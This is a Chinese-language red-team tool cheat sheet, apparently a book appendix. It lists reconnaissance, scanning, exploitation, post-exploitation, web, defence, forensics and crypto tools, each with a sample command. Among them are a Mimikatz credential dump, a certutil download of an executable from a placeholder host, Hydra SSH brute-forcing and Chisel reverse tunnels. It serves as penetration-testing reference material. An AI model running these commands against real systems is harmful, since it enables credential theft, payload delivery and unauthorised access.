# 附录A 红队攻防工具速查表

## 一、信息收集

| 工具 | 用途 | 基本命令 |
|------|------|----------|
| Nmap | 端口扫描与服务识别 | `nmap -sV -sC -O <目标IP>` |
| Masscan | 大规模高速端口扫描 | `masscan -p1-65535 <IP> --rate=10000` |
| Shodan | 互联网设备搜索引擎 | `shodan search apache country:CN` |
| Whois | 域名注册信息查询 | `whois example.com` |
| Sublist3r | 子域名枚举 | `python sublist3r.py -d example.com` |
| Amass | 子域名发现（OWASP） | `amass enum -d example.com` |
| theHarvester | 邮箱/子域名/IP收集 | `theHarvester -d example.com -b google` |
| Recon-ng | 模块化侦察框架 | `recon-ng` → `workspaces create proj` |
| Maltego | 图形化情报分析 | GUI操作，拖拽实体关联分析 |
| DNSRecon | DNS枚举与区域传送 | `dnsrecon -d example.com -t std` |
| FOFA | 网络空间资产搜索 | fofa.info 网页端搜索 |
| Censys | 互联网资产搜索 | `censys search "services.http.response.html:login"` |

## 二、漏洞扫描

| 工具 | 用途 | 基本命令 |
|------|------|----------|
| Nessus | 综合漏洞扫描器 | Web界面操作，新建Scan → 配置目标 |
| OpenVAS | 开源漏洞评估系统 | `gvm-start` 启动Web管理界面 |
| Nikto | Web服务器漏洞扫描 | `nikto -h http://target` |
| SQLMap | SQL注入自动检测与利用 | `sqlmap -u "http://target/?id=1" --dbs` |
| WPScan | WordPress漏洞扫描 | `wpscan --url http://target --enumerate u` |
| Nuclei | 模板化漏洞扫描 | `nuclei -u http://target -t cves/` |
| Xray | 安全评估工具 | `xray webscan --url http://target` |
| Burp Suite | Web应用安全测试平台 | Proxy → 浏览器配置代理 → Intercept |

## 三、漏洞利用

| 工具 | 用途 | 基本命令 |
|------|------|----------|
| Metasploit | 渗透测试框架 | `msfconsole` → `use exploit/...` → `set RHOSTS` → `run` |
| Cobalt Strike | 商业渗透测试平台 | 启动TeamServer → 客户端连接 → 生成Beacon |
| Empire | PowerShell后渗透框架 | `./empire` → `listeners` → `usestager` |
| SearchSploit | Exploit-DB离线搜索 | `searchsploit apache 2.4` |
| BeEF | 浏览器利用框架 | `./beef-xss` → 注入Hook JS |
| POC-T | PoC批量验证框架 | `python POC-T.py -s struts2-045 -t 100` |
| Hydra | 在线密码暴力破解 | `hydra -l admin -P pass.txt ssh://target` |
| John the Ripper | 离线密码破解 | `john --wordlist=rockyou.txt hash.txt` |
| Hashcat | GPU加速密码破解 | `hashcat -m 0 hash.txt rockyou.txt` |

## 四、后渗透与横向移动

| 工具 | 用途 | 基本命令 |
|------|------|----------|
| Mimikatz | Windows凭据提取 | `mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords"` |
| BloodHound | AD攻击路径分析 | SharpHound收集 → Neo4j导入 → GUI分析 |
| Impacket | Windows协议工具集 | `psexec.py user:pass@target` `wmiexec.py user:pass@target cmd` |
| CrackMapExec | 内网批量利用 | `cme smb 192.168.1.0/24 -u admin -p pass` |
| Rubeus | Kerberos攻击工具 | `Rubeus.exe kerberoast` |
| Evil-WinRM | WinRM远程Shell | `evil-winrm -i target -u user -p pass` |
| Chisel | 内网隧道代理 | 服务端: `chisel server -p 8080 --reverse` 客户端: `chisel client IP:8080 R:socks` |
| Ligolo-ng | 隧道代理工具 | 代理端: `./proxy` → 会话端: `./agent -connect IP:11601 -ignore-cert` |
| FRP | 内网穿透代理 | 编辑frpc.ini → `./frpc -c frpc.ini` |
| Certutil | Windows文件下载 | `certutil -urlcache -split -f http://IP/file.exe file.exe` |
| PowerSploit | PowerShell渗透模块 | `Import-Module Invoke-Mimikatz.ps1` |

## 五、Web安全

| 工具 | 用途 | 基本命令 |
|------|------|----------|
| dirb / gobuster | 目录爆破 | `gobuster dir -u http://target -w wordlist.txt` |
| ffuf | 模糊测试工具 | `ffuf -u http://target/FUZZ -w wordlist.txt` |
| XSStrike | XSS漏洞检测 | `python xsstrike.py -u "http://target/?q=test"` |
| Commix | 命令注入利用 | `python commix.py -u "http://target/?cmd="` |
| Wfuzz | Web模糊测试 | `wfuzz -c -z file,wordlist.txt http://target/FUZZ` |
| Arjun | 隐藏参数发现 | `python arjun.py -u http://target` |

## 六、防御与检测

| 工具 | 用途 | 基本命令 |
|------|------|----------|
| Snort | 网络入侵检测 | `snort -c /etc/snort/snort.conf -i eth0` |
| Suricata | 网络威胁检测引擎 | `suricata -c /etc/suricata/suricata.yaml -i eth0` |
| YARA | 恶意样本规则匹配 | `yara rules.yara suspicious_file` |
| Volatility | 内存取证分析 | `volatility -f memdump.raw imageinfo` |
| Wireshark | 网络流量分析 | GUI操作或 `tshark -i eth0 -f "port 80"` |
| ClamAV | 开源杀毒引擎 | `clamscan -r /path/to/scan` |
| OSSEC | 主机入侵检测 | `ossec-control start` |
| ELK Stack | 日志集中分析 | Kibana Web界面查询分析 |

## 七、数字取证

| 工具 | 用途 | 基本命令 |
|------|------|----------|
| Autopsy | 数字取证平台 | GUI操作，创建Case → 添加数据源 |
| FTK Imager | 磁盘镜像工具 | GUI操作，创建磁盘镜像 |
| Sleuth Kit | 磁盘取证工具集 | `fls -r image.dd` / `icat image.dd inode` |
| Binwalk | 固件分析提取 | `binwalk -e firmware.bin` |
| foremost | 文件恢复工具 | `foremost -i image.dd -o output/` |
| ExifTool | 元数据查看 | `exiftool photo.jpg` |

## 八、密码学工具

| 工具 | 用途 | 基本命令 |
|------|------|----------|
| OpenSSL | 加密与证书操作 | `openssl s_client -connect host:443` |
| CyberChef | 编解码与加密分析 | 网页端拖拽操作模块 |
| RsaCtfTool | RSA攻击工具 | `python RsaCtfTool.py --publickey pub.pem --decrypt cipher.txt` |
| GnuPG (gpg) | 文件加密签名 | `gpg -c file.txt` / `gpg --verify sig.txt` |
| hashid | Hash类型识别 | `hashid '5f4dcc3b5aa765d61d8327deb882cf99'` |

> **提示**: 所有工具仅限在授权范围内使用，未经授权对目标系统进行测试属于违法行为。
